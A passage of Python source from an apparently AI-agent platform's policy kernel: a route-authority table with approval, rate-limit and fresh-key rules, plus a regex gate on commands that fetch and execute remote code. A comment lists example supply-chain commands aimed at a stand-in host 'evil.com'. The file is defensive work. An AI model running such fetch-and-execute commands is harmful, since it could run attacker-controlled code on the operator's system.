"""Policy Kernel -- single authority facade for request, action, and feature policy."""

from __future__ import annotations

import os
import re
import threading
import time
from dataclasses import dataclass
from typing import Any, Optional

from fastapi import HTTPException, Request
from starlette.responses import JSONResponse

from aios import config
from aios.core import router
from aios.core.autonomy import AutonomyLedger
from aios.domain.actions.envelope import ActionEnvelope, ActionType
from aios.domain.intelligence.local_work import LOCAL_WORK_ROUTE, LOCAL_WORK_STOP_ROUTE
from aios.domain.policy.decision import PolicyDecision
from aios.interfaces.http import edge_security
from aios.policy.constitution import Constitution, build_constitution
from aios.domain.governance.constitution import ConstitutionSnapshotV1
from aios.application.governance.constitution_authority import ConstitutionAuthority

from aios.runtime import profiles
from aios.security.gateway import (
    RateLimiter,
    Zone,
    classify,
    validate_command,
)


@dataclass(frozen=True)
class RouteAuthority:
    authority_class: str
    rate_limit_per_minute: int
    actor_source: str
    confirm_required: bool = False
    audit_event: str = ""
    body_limit_bytes: int | None = None
    action_type: ActionType = ActionType.UNKNOWN
    capability_required: Optional[str] = None
    policy_version: str = "v1"
    #: Whether a YELLOW route wants the operator's key from the last 15 minutes.
    #: Pressing the emergency stop does not: whoever has to look for a key first
    #: cannot stop anything in time (releasing it does). Nor do the answers to
    #: GAGOS's questions: the yes and no to a goal of its own, whose result only the
    #: operator merges, and to a sentence about the operator, which advises and
    #: never replaces an approval. Like a work request, they want it only where
    #: others can reach the API (``require_work_operator``).
    needs_fresh_key: bool = True
    #: True when an unbonded caller must not reach this route -- because it
    #: discloses the operator's own data, or spends the operator's resources.
    #:
    #: WHY THIS EXISTS. The bonded-read gate keyed its decision on the HTTP
    #: VERB (`_READ_METHODS = {"GET","HEAD"}`), while confidentiality depends on
    #: what a route SERVES. `POST /api/v1/memory/search` is semantic recall over
    #: the operator's memory -- a read by every meaning except the verb -- so the
    #: gate never inspected it, and an anonymous session minted from the public
    #: `POST /auth/session` was served. Measured 2026-09-13: of the 17 GREEN
    #: routes reachable by a non-GET method, five answered an unbonded caller and
    #: three of those disclosed or spent something that is the operator's.
    #:
    #: `None` means UNDECLARED and is treated as True by the gate: a new GREEN
    #: route that forgets to answer this question is protected rather than
    #: exposed. `tests/test_route_authority_declares_what_it_serves.py` fails on
    #: any `None`, so the fail-closed default is a backstop and not the norm.
    #:
    #: Scoped to GREEN deliberately. YELLOW and RED already require the operator
    #: through `action_guard`, and his fresh key (`needs_fresh_key`); adding a
    #: second, differently-worded gate in front of them would duplicate a control
    #: rather than close a hole.
    serves_operator_data: bool | None = None


#: Commands that FETCH AND EXECUTE remote code. Each of these runs
#: attacker-controlled code as an ordinary part of doing its job -- `pip` runs
#: setup.py, `npm` runs postinstall hooks, `git clone` can carry hooks and
#: submodules -- so authorising "run a command" must not authorise them.
#:
#: INVARIANT IV, measured 2026-09-06 and unchanged since 16 August:
#:     YELLOW  pip install evil-pkg
#:     YELLOW  npm install evil-pkg
#:     YELLOW  git clone https://evil.com/x.git
#:     RED     curl https://evil.com
#: The three most common supply-chain RCE vectors were one approval away while
#: the obvious one was hard-blocked -- and earned autonomy could clear them with
#: NO approval at all.
#:
#: This gate lives in the KERNEL, above the gateway, because
#: `aios/security/gateway.py` is frozen (AGENTS.md VIII): its `_CAUTION_PATTERNS`
#: classification is deliberately untouched here. A proposal to carry this
#: natively in the gateway belongs in a section-VIII amendment, not in this file.
_NETWORK_FETCH_PATTERNS: tuple[re.Pattern[str], ...] = tuple(
    re.compile(p, re.IGNORECASE)
    for p in (
        r"\b(?:python\s+-m\s+)?pip\d?\s+install\b",
        r"\buv\s+pip\s+install\b",
        r"\buvx?\s+(?:add|tool\s+install)\b",
        r"\bnpm\s+(?:install|i|ci|add)\b",
        r"\b(?:pnpm|yarn|bun)\s+(?:install|add)\b",
        r"\bnpx\s+",
        r"\bgit\s+clone\b",
        r"\bgit\s+submodule\s+(?:update|add)\b",
        r"\bcargo\s+install\b",
        r"\bgo\s+(?:get|install)\b",
        r"\bgem\s+install\b",
        r"\bpoetry\s+add\b",
        r"\bconda\s+install\b",
    )
)

#: Capability name reported on a decision that needs the operator grant.
NETWORK_FETCH_CAPABILITY = "network.fetch"


def requires_network_capability(command: str) -> bool:
    """True when *command* fetches and executes remote code.

    Deliberately independent of the gateway's zone: this asks "does this reach
    out and run someone else's code", which is a different question from "how
    destructive is it locally".
    """
    return any(pattern.search(command or "") for pattern in _NETWORK_FETCH_PATTERNS)


@dataclass(frozen=True)
class AuthorityDecision:
    allowed: bool = False
    blocked: bool = False
    requires_approval: bool = False
    zone: Zone = Zone.RED
    reason: str = ""
    command: str = ""
    #: Capability the caller must hold for this command, when an ordinary
    #: approval is not sufficient on its own (see NETWORK_FETCH_CAPABILITY).
    capability_required: Optional[str] = None
    #: WHICH control produced this decision, when it is a refusal.
    #:
    #: Before 2026-09-03 a refusal carried only a free-text `reason`, so
    #: "refused because a RED control fired" was indistinguishable from
    #: "refused because the argument was malformed" -- the two look identical to
    #: anything reading state afterwards. Organ 55's M1 turns on exactly that
    #: distinction: a refusal for an unrelated reason is a classification
    #: accident, not a governance win, and scoring it as one would let the
    #: system pass by luck.
    #:
    #: Values are the identity of the code path, not the zone: `security_gateway`
    #: (the classifier blocked it), `execute_approved` (human approval cannot
    #: authorise a RED action), `command_limit` (a resource guard, deliberately
    #: NOT a RED control).
    control: str = ""


@dataclass(frozen=True)
class ExecutionPolicy:
    """Container-vs-host execution decision produced by the policy kernel."""

    backend: str
    isolated: bool
    reason: str


_ROUTE_AUTHORITY: dict[str, RouteAuthority] = {
    # ------------------------------------------------------------------ #
    # Actions
    # ------------------------------------------------------------------ #
    "/api/v1/reflect": RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="reflect",
        action_type=ActionType.REFLECT,
        # MEASURED 401: reflection over operator context
        serves_operator_data=True,
    ),
    "/api/v1/plan": RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="plan",
        action_type=ActionType.PLAN,
        # MEASURED served: spends the operator's planner/LLM on a caller's goal
        serves_operator_data=True,
    ),
    "/api/v1/execute": RouteAuthority(
        "YELLOW",
        30,
        "session",
        audit_event="approved_execute",
        action_type=ActionType.COMMAND,
    ),
    "/api/v1/approval/req": RouteAuthority(
        "YELLOW",
        10,
        "session",
        audit_event="approval_decision",
        action_type=ActionType.APPROVAL_RESOLUTION,
    ),
    "/api/v1/rollback": RouteAuthority(
        "YELLOW", 10, "session", audit_event="rollback", action_type=ActionType.ROLLBACK
    ),
    "/api/v1/self-analysis/proposals/{proposal_id}/apply": RouteAuthority(
        "YELLOW",
        10,
        "server-session",
        audit_event="proposal_apply",
        action_type=ActionType.PROPOSAL_APPLY,
    ),
    "/api/v1/self-analysis/proposals/{proposal_id}/reject": RouteAuthority(
        "YELLOW",
        10,
        "server-session",
        audit_event="proposal_reject",
        action_type=ActionType.PROPOSAL_REJECT,
    ),
    # ------------------------------------------------------------------ #
    # Auth
    # ------------------------------------------------------------------ #
    "/api/v1/auth/session": RouteAuthority(
        "GREEN",
        60,
        "public",
        audit_event="auth_session",
        action_type=ActionType.AUTH_SESSION_CREATE,
        # public by necessity: this is where a session comes from
        serves_operator_data=False,
    ),
    "/api/v1/auth/enroll": RouteAuthority(
        # Bootstrap is already one-time and identity-gated inside the
        # enrollment service; no existing Human Sovereign exists yet from
        # which an exact capability could be issued.
        "GREEN",
        3,
        "public",
        audit_event="auth_operator_enroll",
        action_type=ActionType.AUTH_OPERATOR_ENROLL,
        # the bonding ceremony's first step: there is no bond to require yet.
        serves_operator_data=False,
    ),
    "/api/v1/auth/login": RouteAuthority(
        "GREEN",
        10,
        "public",
        audit_event="auth_operator_login",
        action_type=ActionType.AUTH_OPERATOR_LOGIN,
        # public by necessity: the bonding entry point
        serves_operator_data=False,
    ),
    "/api/v1/auth/reauth": RouteAuthority(
        # The credential itself is the authentication proof and the handler
        # rotates the session; requiring a pre-existing capability here would
        # make the privileged authentication bootstrap circular.
        "GREEN",
        10,
        "session",
        audit_event="auth_operator_reauth",
        action_type=ActionType.AUTH_OPERATOR_REAUTH,
        # the ceremony's re-authentication step; it TAKES a credential and
        # rotates the session, so requiring a prior bond would make a lost or
        # expired session unrecoverable.
        serves_operator_data=False,
    ),
    "/api/v1/governance/emergency-stop/engage": RouteAuthority(
        "YELLOW",
        5,
        "server-session",
        audit_event="emergency_stop_engage",
        action_type=ActionType.EMERGENCY_STOP_ENGAGE,
        capability_required="emergency_stop.engage",
        needs_fresh_key=False,
    ),
    "/api/v1/governance/emergency-stop/clear": RouteAuthority(
        "YELLOW",
        5,
        "server-session",
        audit_event="emergency_stop_clear",
        action_type=ActionType.EMERGENCY_STOP_CLEAR,
        capability_required="emergency_stop.clear",
    ),
    # ------------------------------------------------------------------ #
    # Constitutional Amendments (organ 45)
    # ------------------------------------------------------------------ #
    "/api/v1/governance/amendments/propose": RouteAuthority(
        "YELLOW",
        10,
        "server-session",
        audit_event="constitutional_amendment_propose",
        action_type=ActionType.CONSTITUTIONAL_AMENDMENT_PROPOSE,
    ),
    "/api/v1/governance/amendments/{proposal_id}/critique": RouteAuthority(
        "YELLOW",
        20,
        "server-session",
        audit_event="constitutional_amendment_critique",
        action_type=ActionType.CONSTITUTIONAL_AMENDMENT_CRITIQUE,
    ),
    "/api/v1/governance/amendments/{proposal_id}/simulate": RouteAuthority(
        "YELLOW",
        20,
        "server-session",
        audit_event="constitutional_amendment_simulate",
        action_type=ActionType.CONSTITUTIONAL_AMENDMENT_SIMULATE,
    ),
    "/api/v1/governance/amendments/{proposal_id}/ratify": RouteAuthority(
        "YELLOW",
        3,
        "server-session",
        confirm_required=True,
        audit_event="constitutional_amendment_ratify",
        action_type=ActionType.CONSTITUTIONAL_AMENDMENT_RATIFY,
        capability_required="constitutional_amendment.ratify",
    ),
    "/api/v1/governance/amendments/{proposal_id}/reject": RouteAuthority(
        "YELLOW",
        10,
        "server-session",
        audit_event="constitutional_amendment_reject",
        action_type=ActionType.CONSTITUTIONAL_AMENDMENT_REJECT,
    ),
    "/api/v1/governance/amendments/{proposal_id}/activate": RouteAuthority(
        "YELLOW",
        3,
        "server-session",
        confirm_required=True,
        audit_event="constitutional_amendment_activate",
        action_type=ActionType.CONSTITUTIONAL_AMENDMENT_ACTIVATE,
        capability_required="constitutional_amendment.activate",
    ),
    "/api/v1/governance/amendments/{proposal_id}/rollback": RouteAuthority(
        "YELLOW",
        3,
        "server-session",
        confirm_required=True,
        audit_event="constitutional_amendment_rollback",
        action_type=ActionType.CONSTITUTIONAL_AMENDMENT_ROLLBACK,
        capability_required="constitutional_amendment.rollback",
    ),
    # ------------------------------------------------------------------ #
    # Constitutional Learning (organ 46)
    # ------------------------------------------------------------------ #
    "/api/v1/governance/lessons/propose": RouteAuthority(
        "YELLOW",
        10,
        "server-session",
        audit_event="constitutional_lesson_propose",
        action_type=ActionType.CONSTITUTIONAL_LESSON_PROPOSE,
    ),
    "/api/v1/governance/lessons/{lesson_id}/draft-amendment": RouteAuthority(
        "YELLOW",
        10,
        "server-session",
        audit_event="constitutional_lesson_draft_amendment",
        action_type=ActionType.CONSTITUTIONAL_LESSON_DRAFT_AMENDMENT,
    ),
    "/api/v1/governance/lessons/check-simulations": RouteAuthority(
        "YELLOW",
        20,
        "server-session",
        audit_event="constitutional_lesson_check_simulations",
        action_type=ActionType.CONSTITUTIONAL_LESSON_CHECK_SIMULATIONS,
    ),
    # ------------------------------------------------------------------ #
    # Council
    # ------------------------------------------------------------------ #
    "/api/v1/council/missions": RouteAuthority(
        "YELLOW",
        20,
        "session",
        audit_event="council_mission",
        action_type=ActionType.COUNCIL_MISSION,
    ),
    "/api/v1/council/missions/{mission_id}/rollback": RouteAuthority(
        "YELLOW",
        60,
        "session",
        audit_event="council_mission_rollback",
        action_type=ActionType.COUNCIL_MISSION_ROLLBACK,
    ),
    "/api/v1/council/approve": RouteAuthority(
        "YELLOW",
        30,
        "session",
        audit_event="council_approve",
        action_type=ActionType.COUNCIL_APPROVE,
    ),
    "/api/v1/council/reject": RouteAuthority(
        "YELLOW",
        30,
        "session",
        audit_event="council_reject",
        action_type=ActionType.COUNCIL_REJECT,
    ),
    # ------------------------------------------------------------------ #
    # Local Workforce
    # ------------------------------------------------------------------ #
    "/api/v1/local-workforce/refresh": RouteAuthority(
        "YELLOW",
        30,
        "session",
        audit_event="local_workforce_refresh",
        action_type=ActionType.LOCAL_WORKFORCE_REFRESH,
    ),
    "/api/v1/local-workforce/{model_id}/approve": RouteAuthority(
        "YELLOW",
        30,
        "session",
        audit_event="local_workforce_approve",
        action_type=ActionType.LOCAL_WORKFORCE_APPROVE,
    ),
    "/api/v1/local-workforce/{model_id}/profiles": RouteAuthority(
        "YELLOW",
        30,
        "session",
        audit_event="local_workforce_profiles",
        action_type=ActionType.LOCAL_WORKFORCE_PROFILES,
    ),
    "/api/v1/hiring/call": RouteAuthority(
        "YELLOW",
        20,
        "session",
        audit_event="intelligence_hiring",
        action_type=ActionType.INTELLIGENCE_HIRING,
    ),
    "/api/v1/skills/reuse": RouteAuthority(
        "YELLOW",
        30,
        "session",
        audit_event="skill_reuse",
        action_type=ActionType.SKILL_REUSE,
    ),
    "/api/v1/skills/{skill_id}/versions/{version}/activate": RouteAuthority(
        "YELLOW",
        10,
        "session",
        audit_event="skill_activate",
        action_type=ActionType.SKILL_ACTIVATION,
    ),
    "/api/v1/maintenance/scans": RouteAuthority(
        "YELLOW",
        20,
        "session",
        audit_event="maintenance_scan",
        action_type=ActionType.MAINTENANCE_SCAN,
    ),
    "/api/v1/maintenance/repairs/missions": RouteAuthority(
        "YELLOW",
        20,
        "session",
        audit_event="maintenance_repair_create",
        action_type=ActionType.MAINTENANCE_REPAIR_CREATE,
    ),
    "/api/v1/maintenance/repairs/{mission_id}/approve": RouteAuthority(
        "YELLOW",
        20,
        "session",
        audit_event="maintenance_repair_approve",
        action_type=ActionType.MAINTENANCE_REPAIR_APPROVE,
    ),
    "/api/v1/maintenance/repairs/run": RouteAuthority(
        "YELLOW",
        20,
        "session",
        audit_event="maintenance_repair_run",
        action_type=ActionType.MAINTENANCE_REPAIR_RUN,
    ),
    "/api/v1/maintenance/repairs/{mission_id}/status": RouteAuthority(
        "GREEN",
        60,
        "session",
        audit_event="maintenance_repair_status",
        action_type=ActionType.PLAN,
    ),
    # The operator's tasks for GAGOS's workshop (2026-11-03). Adding one queues
    # work that spends model calls and ends in a PR, so it is YELLOW.
    "/api/gagos/tasks": RouteAuthority(
        "YELLOW",
        20,
        "session",
        audit_event="gagos_task_add",
        action_type=ActionType.GAGOS_TASK_ADD,
    ),
    # "Make it a job" (2026-12-27): a task in the operator's own words. It ends in a pull
    # request that only they merge, so like their yes to a goal it wants no fresh key.
    "/api/gagos/jobs": RouteAuthority(
        "YELLOW",
        20,
        "session",
        audit_event="gagos_job",
        action_type=ActionType.GAGOS_TASK_ADD,
        needs_fresh_key=False,
    ),
    "/api/gagos/tasks/{task_id}/cancel": RouteAuthority(
        "YELLOW",
        20,
        "session",
        audit_event="gagos_task_cancel",
        action_type=ActionType.GAGOS_TASK_CANCEL,
        needs_fresh_key=False,
    ),
    # His yes to a goal GAGOS asked about (2026-12-27). It becomes a mission in his
    # signed envelope and ends in a pull request that only he merges.
    "/api/gagos/tasks/{task_id}/let": RouteAuthority(
        "YELLOW",
        20,
        "session",
        audit_event="gagos_task_let",
        action_type=ActionType.GAGOS_TASK_LET,
        needs_fresh_key=False,
    ),
    # Whether a day with GAGOS was useful (from 2027-01-08). It changes nothing but
    # the count of the operator's thirty days, and only they can say it.
    "/api/gagos/useful-day": RouteAuthority(
        "GREEN",
        20,
        "session",
        audit_event="gagos_useful_day",
        action_type=ActionType.GAGOS_USEFUL_DAY,
        serves_operator_data=True,
    ),
    # GAGOS's daily envelope (2026-11-12): his once-a-day signature lets GAGOS
    # originate missions inside it, so signing is YELLOW, like approving a
    # repair; ending it only takes authority away, and is YELLOW for its audit.
    "/api/gagos/envelope": RouteAuthority(
        "YELLOW",
        10,
        "session",
        audit_event="gagos_envelope_sign",
        action_type=ActionType.GAGOS_ENVELOPE_SIGN,
    ),
    "/api/gagos/envelope/revoke": RouteAuthority(
        "YELLOW",
        20,
        "session",
        audit_event="gagos_envelope_revoke",
        action_type=ActionType.GAGOS_ENVELOPE_REVOKE,
    ),
    # GAGOS's standing skill envelope (2026-11-18): his signature for a period
    # lets GAGOS activate review-ready skills without asking each time, so
    # signing is YELLOW, like the mission envelope's; ending it only takes
    # authority away, and is YELLOW for its audit.
    "/api/gagos/skill-envelope": RouteAuthority(
        "YELLOW",
        10,
        "session",
        audit_event="gagos_skill_envelope_sign",
        action_type=ActionType.GAGOS_SKILL_ENVELOPE_SIGN,
    ),
    "/api/gagos/skill-envelope/revoke": RouteAuthority(
        "YELLOW",
        20,
        "session",
        audit_event="gagos_skill_envelope_revoke",
        action_type=ActionType.GAGOS_SKILL_ENVELOPE_REVOKE,
    ),
    "/api/v1/local-workforce/{model_id}/qualify": RouteAuthority(
        "YELLOW",
        30,
        "session",
        audit_event="local_workforce_qualify",
        action_type=ActionType.LOCAL_WORKFORCE_QUALIFY,
    ),
    "/api/v1/local-workforce/{model_id}/health-check": RouteAuthority(
        "YELLOW",
        30,
        "session",
        audit_event="local_workforce_health_check",
        action_type=ActionType.LOCAL_WORKFORCE_HEALTH_CHECK,
    ),
    # ------------------------------------------------------------------ #
    # Execution debugger
    # ------------------------------------------------------------------ #
    "/api/v1/execution/debugger/step": RouteAuthority(
        "YELLOW",
        30,
        "session",
        audit_event="execution_debugger_step",
        action_type=ActionType.EXECUTION_DEBUGGER_STEP,
    ),
    "/api/v1/execution/debugger/resume": RouteAuthority(
        "YELLOW",
        30,
        "session",
        audit_event="execution_debugger_resume",
        action_type=ActionType.EXECUTION_DEBUGGER_RESUME,
    ),
    # ------------------------------------------------------------------ #
    # Development
    # ------------------------------------------------------------------ #
    "/api/v1/development/autonomy/revoke": RouteAuthority(
        "YELLOW",
        10,
        "server-session",
        audit_event="development_autonomy_revoke",
        action_type=ActionType.DEVELOPMENT_AUTONOMY_REVOKE,
    ),
    "/api/v1/development/curriculum": RouteAuthority(
        "GREEN",
        30,
        "server-session",
        audit_event="development_curriculum",
        action_type=ActionType.DEVELOPMENT_CURRICULUM,
        # server-session actor; operator development state
        serves_operator_data=True,
    ),
    "/api/v1/development/curriculum/proposals/accept": RouteAuthority(
        "YELLOW",
        10,
        "server-session",
        audit_event="development_curriculum_accept",
        action_type=ActionType.DEVELOPMENT_CURRICULUM_ACCEPT,
    ),
    # ------------------------------------------------------------------ #
    # Memory
    # ------------------------------------------------------------------ #
    "/api/v1/memory/search": RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="memory_search",
        action_type=ActionType.MEMORY_SEARCH,
        # MEASURED served: semantic recall over the operator's own memory
        serves_operator_data=True,
    ),
    "/api/v1/memory/consolidate": RouteAuthority(
        "YELLOW",
        10,
        "server-session",
        audit_event="memory_consolidate",
        action_type=ActionType.MEMORY_CONSOLIDATE,
    ),
    "/api/v1/conversation/session": RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="conversation_start",
        action_type=ActionType.CONVERSATION_START,
        # scoped to the CALLER'S OWN session via _require_cookie_session
        serves_operator_data=False,
    ),
    "/api/v1/conversation/correction": RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="conversation_correct",
        action_type=ActionType.CONVERSATION_CORRECT,
        # MEASURED 401: operator lineage
        serves_operator_data=True,
    ),
    "/api/v1/alignment/feedback": RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="alignment_feedback",
        action_type=ActionType.ALIGNMENT_FEEDBACK,
        # MEASURED 422: operator evaluation of a session
        serves_operator_data=True,
    ),
    "/api/v1/conversation/correction/clear": RouteAuthority(
        "YELLOW",
        30,
        "session",
        audit_event="conversation_clear",
        action_type=ActionType.CONVERSATION_CLEAR,
    ),
    "/api/v1/memory/facts/pending/{proposal_id}/approve": RouteAuthority(
        "YELLOW",
        30,
        "session",
        audit_event="fact_approve",
        action_type=ActionType.FACT_APPROVE,
        needs_fresh_key=False,
    ),
    "/api/v1/memory/facts/pending/{proposal_id}/reject": RouteAuthority(
        "YELLOW",
        30,
        "session",
        audit_event="fact_reject",
        action_type=ActionType.FACT_REJECT,
        needs_fresh_key=False,
    ),
    "/api/v1/memory/facts": RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="fact_propose",
        action_type=ActionType.FACT_PROPOSE,
        # MEASURED 401: promotes operator facts
        serves_operator_data=True,
    ),
    "/api/v1/memory/facts/reconcile": RouteAuthority(
        "YELLOW",
        30,
        "session",
        audit_event="fact_reconcile",
        action_type=ActionType.FACT_RECONCILE,
    ),
    "/api/v1/knowledge/ingest": RouteAuthority(
        "YELLOW",
        30,
        "server-session",
        audit_event="knowledge_ingest",
        action_type=ActionType.KNOWLEDGE_INGEST,
    ),
    "/api/v1/knowledge/sources/{source_id}": RouteAuthority(
        "YELLOW",
        30,
        "server-session",
        audit_event="knowledge_delete",
        action_type=ActionType.KNOWLEDGE_DELETE,
    ),
    # ------------------------------------------------------------------ #
    # Projects
    # ------------------------------------------------------------------ #
    "/api/v1/projects/passport/scan": RouteAuthority(
        "GREEN",
        30,
        "session",
        audit_event="project_passport_scan",
        action_type=ActionType.PROJECT_PASSPORT_SCAN,
        # MEASURED 401: scans operator projects
        serves_operator_data=True,
    ),
    "/api/v1/projects/scope-hints": RouteAuthority(
        "GREEN",
        60,
        "session",
        audit_event="project_scope_hints",
        action_type=ActionType.PROJECT_SCOPE_HINTS,
        # MEASURED served: returned real host filesystem paths
        serves_operator_data=True,
    ),
    # ------------------------------------------------------------------ #
    # Operator preferences (organ 27)
    # ------------------------------------------------------------------ #
    "/api/v1/preferences": RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="preference_save",
        action_type=ActionType.PREFERENCE_SAVE,
        # MEASURED 401: operator preferences
        serves_operator_data=True,
    ),
    "/api/v1/preferences/{preference_id}/withdraw": RouteAuthority(
        "GREEN",
        60,
        "session",
        audit_event="preference_withdraw",
        action_type=ActionType.PREFERENCE_WITHDRAW,
        # MEASURED 401: operator preferences
        serves_operator_data=True,
    ),
    # ------------------------------------------------------------------ #
    # Security
    # ------------------------------------------------------------------ #
    "/api/v1/security/tokens/rotate": RouteAuthority(
        "YELLOW",
        3,
        "server-session",
        confirm_required=True,
        audit_event="audit_key_rotate",
        action_type=ActionType.SECURITY_TOKENS_ROTATE,
    ),
    "/api/v1/security/api-token/rotate": RouteAuthority(
        "YELLOW",
        3,
        "server-session",
        confirm_required=True,
        audit_event="api_token_rotate",
        action_type=ActionType.SECURITY_API_TOKEN_ROTATE,
    ),
    "/api/v1/security/sandbox/clear": RouteAuthority(
        "RED",
        10,
        "server-session",
        confirm_required=True,
        audit_event="sandbox_clear",
        action_type=ActionType.SECURITY_SANDBOX_CLEAR,
    ),
    # ------------------------------------------------------------------ #
    # Files
    # ------------------------------------------------------------------ #
    "/api/v1/files/read": RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="files_read",
        action_type=ActionType.FILES_READ,
        # scope-locked to training_ground/; MEASURED .env 403, traversal 403
        serves_operator_data=False,
    ),
    "/api/v1/files/edit": RouteAuthority(
        "YELLOW",
        60,
        "session",
        audit_event="files_edit",
        action_type=ActionType.FILES_EDIT,
    ),
    # ------------------------------------------------------------------ #
    # Sovereignty / runtime
    # ------------------------------------------------------------------ #
    "/api/v1/hibernation/run": RouteAuthority(
        "YELLOW",
        10,
        "server-session",
        audit_event="hibernation_run",
        action_type=ActionType.HIBERNATION_RUN,
    ),
    "/api/v1/audit/anchor/verify": RouteAuthority(
        "YELLOW",
        20,
        "server-session",
        audit_event="audit_anchor_verify",
        action_type=ActionType.AUDIT_ANCHOR_VERIFY,
    ),
    "/api/v1/policy/propose": RouteAuthority(
        "YELLOW",
        10,
        "server-session",
        audit_event="policy_propose",
        action_type=ActionType.POLICY_PROPOSE,
    ),
    "/api/v1/pheromones/deposit": RouteAuthority(
        "YELLOW",
        60,
        "server-session",
        audit_event="pheromone_deposit",
        action_type=ActionType.PHEROMONE_DEPOSIT,
    ),
    "/api/v1/pheromones/reinforce": RouteAuthority(
        "YELLOW",
        60,
        "server-session",
        audit_event="pheromone_reinforce",
        action_type=ActionType.PHEROMONE_REINFORCE,
    ),
    "/api/v1/pheromones/decay": RouteAuthority(
        "YELLOW",
        5,
        "server-session",
        audit_event="pheromone_decay",
        action_type=ActionType.PHEROMONE_DECAY,
    ),
    "/api/v1/runtime/surface/emit": RouteAuthority(
        "YELLOW",
        60,
        "server-session",
        audit_event="surface_emit",
        action_type=ActionType.RUNTIME_SURFACE_EMIT,
    ),
    "/api/v1/runtime/surface/{signal_id}": RouteAuthority(
        "YELLOW",
        30,
        "server-session",
        audit_event="surface_revoke",
        action_type=ActionType.RUNTIME_SURFACE_REVOKE,
    ),
    "/api/v1/runtime/surface/sweep": RouteAuthority(
        "YELLOW",
        5,
        "server-session",
        audit_event="surface_sweep",
        action_type=ActionType.RUNTIME_SURFACE_SWEEP,
    ),
    "/api/v1/runtime/rollbacks/register": RouteAuthority(
        "YELLOW",
        30,
        "server-session",
        audit_event="rollback_register",
        action_type=ActionType.RUNTIME_ROLLBACK_REGISTER,
    ),
    "/api/v1/runtime/rollbacks/prune": RouteAuthority(
        "YELLOW",
        5,
        "server-session",
        audit_event="rollback_prune",
        action_type=ActionType.RUNTIME_ROLLBACK_PRUNE,
    ),
    "/api/v1/policy/{policy_id}/vote": RouteAuthority(
        "YELLOW",
        20,
        "server-session",
        audit_event="policy_vote",
        action_type=ActionType.POLICY_VOTE,
    ),
    "/api/v1/policy/{policy_id}/enact": RouteAuthority(
        "YELLOW",
        10,
        "server-session",
        audit_event="policy_enact",
        action_type=ActionType.POLICY_ENACT,
    ),
    "/api/v1/policy/{policy_id}/suspend": RouteAuthority(
        "YELLOW",
        10,
        "server-session",
        audit_event="policy_suspend",
        action_type=ActionType.POLICY_SUSPEND,
    ),
    "/api/v1/council/services/{name}/start": RouteAuthority(
        "YELLOW",
        10,
        "server-session",
        audit_event="council_service_start",
        action_type=ActionType.COUNCIL_SERVICE_START,
    ),
    "/api/v1/council/services/{name}/stop": RouteAuthority(
        "YELLOW",
        10,
        "server-session",
        audit_event="council_service_stop",
        action_type=ActionType.COUNCIL_SERVICE_STOP,
    ),
    # ------------------------------------------------------------------ #
    # System
    # ------------------------------------------------------------------ #
    "/api/v1/intent/preview": RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="intent_preview",
        action_type=ActionType.INTENT_PREVIEW,
        # deliberately public; pinned by tests/adversarial/test_api_security.py
        serves_operator_data=False,
    ),
    "/api/v1/security/classify": RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="security_classify",
        action_type=ActionType.SECURITY_CLASSIFY,
        # classifies a string the caller supplied; discloses no operator data
        serves_operator_data=False,
    ),
    "/api/v1/system/config": RouteAuthority(
        "YELLOW",
        10,
        "server-session",
        audit_event="system_config",
        action_type=ActionType.SYSTEM_CONFIG,
    ),
    "/api/v1/system/restart": RouteAuthority(
        "RED",
        3,
        "server-session",
        confirm_required=True,
        audit_event="system_restart",
        action_type=ActionType.SYSTEM_RESTART,
    ),
    # ------------------------------------------------------------------ #
    # V10 sanitation
    # ------------------------------------------------------------------ #
    "/api/v1/v10/vulture/scan": RouteAuthority(
        "YELLOW",
        5,
        "server-session",
        audit_event="v10_vulture_scan",
        body_limit_bytes=128_000,
        action_type=ActionType.V10_VULTURE_SCAN,
    ),
    "/api/v1/v10/ecosystem/scan": RouteAuthority(
        "YELLOW",
        5,
        "server-session",
        audit_event="v10_ecosystem_scan",
        body_limit_bytes=32_000,
        action_type=ActionType.V10_ECOSYSTEM_SCAN,
    ),
    # ------------------------------------------------------------------ #
    # Voice
    # ------------------------------------------------------------------ #
    "/api/v1/voice/transcribe": RouteAuthority(
        "YELLOW",
        30,
        "session",
        audit_event="voice_transcribe",
        action_type=ActionType.VOICE_TRANSCRIBE,
    ),
    "/api/v1/voice/speak": RouteAuthority(
        "YELLOW",
        60,
        "session",
        audit_event="voice_speak",
        action_type=ActionType.VOICE_SPEAK,
    ),
    # ------------------------------------------------------------------ #
    # Main app routes
    # ------------------------------------------------------------------ #
    "/api/v1/chat": RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="chat",
        action_type=ActionType.CHAT,
        # chat stays usable with the legacy conversation cookie -- a stated
        # product decision (see edge_security), not an oversight. Gating it here
        # would break the main UI flow. RESIDUAL: an unbonded local process can
        # therefore still hold a conversation. Revisit with the bond ceremony.
        serves_operator_data=False,
    ),
    "/api/v1/chat/warm": RouteAuthority(
        "GREEN",
        12,
        "session",
        audit_event="chat_warm",
        action_type=ActionType.CHAT,
        # fills the operator's memory with the operator's model.
        serves_operator_data=True,
    ),
    "/api/v1/chat/human-state/correct": RouteAuthority(
        "GREEN",
        60,
        "session",
        audit_event="human_state_correct",
        action_type=ActionType.HUMAN_STATE_CORRECT,
        # corrects the state of a chat turn the caller already holds.
        serves_operator_data=False,
    ),
    "/api/generate": RouteAuthority(
        "GREEN",
        120,
        "session",
        audit_event="generate",
        action_type=ActionType.GENERATE,
        # the SSE turn spine behind chat; same stated decision, same residual.
        serves_operator_data=False,
    ),
    "/api/terminal": RouteAuthority(
        "YELLOW",
        20,
        "session",
        audit_event="terminal_command",
        action_type=ActionType.COMMAND,
    ),
    "/api/v1/memory/compact": RouteAuthority(
        "YELLOW",
        5,
        "server-session",
        audit_event="memory_compact",
        action_type=ActionType.MEMORY_COMPACT,
    ),
}

_ROUTE_AUTHORITY[LOCAL_WORK_ROUTE] = _ROUTE_AUTHORITY["/api/generate"]
_ROUTE_AUTHORITY[LOCAL_WORK_STOP_ROUTE] = RouteAuthority(
